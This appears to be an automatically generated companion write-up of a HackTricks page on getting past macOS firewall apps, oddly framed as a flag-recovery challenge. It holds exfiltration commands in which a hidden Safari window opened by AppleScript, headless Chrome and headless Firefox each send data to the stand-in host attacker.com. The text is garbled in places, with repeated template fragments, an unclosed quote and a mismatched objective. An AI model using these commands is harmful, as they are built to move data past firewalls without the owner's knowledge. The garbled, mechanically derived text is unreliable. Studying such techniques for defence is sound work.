# macOS Bypassing Firewalls

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-BF0DEACD42803802`
> Repository: shishirsub10/hacktricks
> Original path: macos-hardening/macos-security-and-privilege-escalation/macos-bypassing-firewalls.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/macos-hardening/macos-security-and-privilege-escalation/macos-bypassing-firewalls.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `networking`
**Platform:** Unknown
**Difficulty:** 

## Description

The following techniques were found working in some macOS firewall apps.

## Concept

The following techniques were found working in some macOS firewall apps.

## Objective

Reproduce the documented solution for macOS Bypassing Firewalls and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- The following techniques were found working in some macOS firewall apps.

## Tools

curl, whois

## Phases

### analysis: Check allowed traffic

Knowing the allowed traffic will help you identify potentially whitelisted domains or which applications are allowed to access them

```bash
lsof -i TCP -sTCP:ESTABLISHED
```

### analysis: Via Browser apps

oascript Google Chrome {% code overflow="wrap" %} Firefox Safari

Documented artifact:
tell application "Safari"
    run
    tell application "Finder" to set visible of process "Safari" to false
    make new document
    set the URL of document 1 to "https://attacker.com?data=data%20to%20exfil
end tell

### analysis: Via Browser apps (command 2)

oascript Google Chrome {% code overflow="wrap" %} Firefox Safari

```bash
"Google Chrome" --crash-dumps-dir=/tmp --headless "https://attacker.com?data=data%20to%20exfil"
```

### analysis: Via Browser apps (command 3)

oascript Google Chrome {% code overflow="wrap" %} Firefox Safari

```bash
firefox-bin --headless "https://attacker.com?data=data%20to%20exfil"
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `macos-hardening/macos-security-and-privilege-escalation/macos-bypassing-firewalls.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/macos-hardening/macos-security-and-privilege-escalation/macos-bypassing-firewalls.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
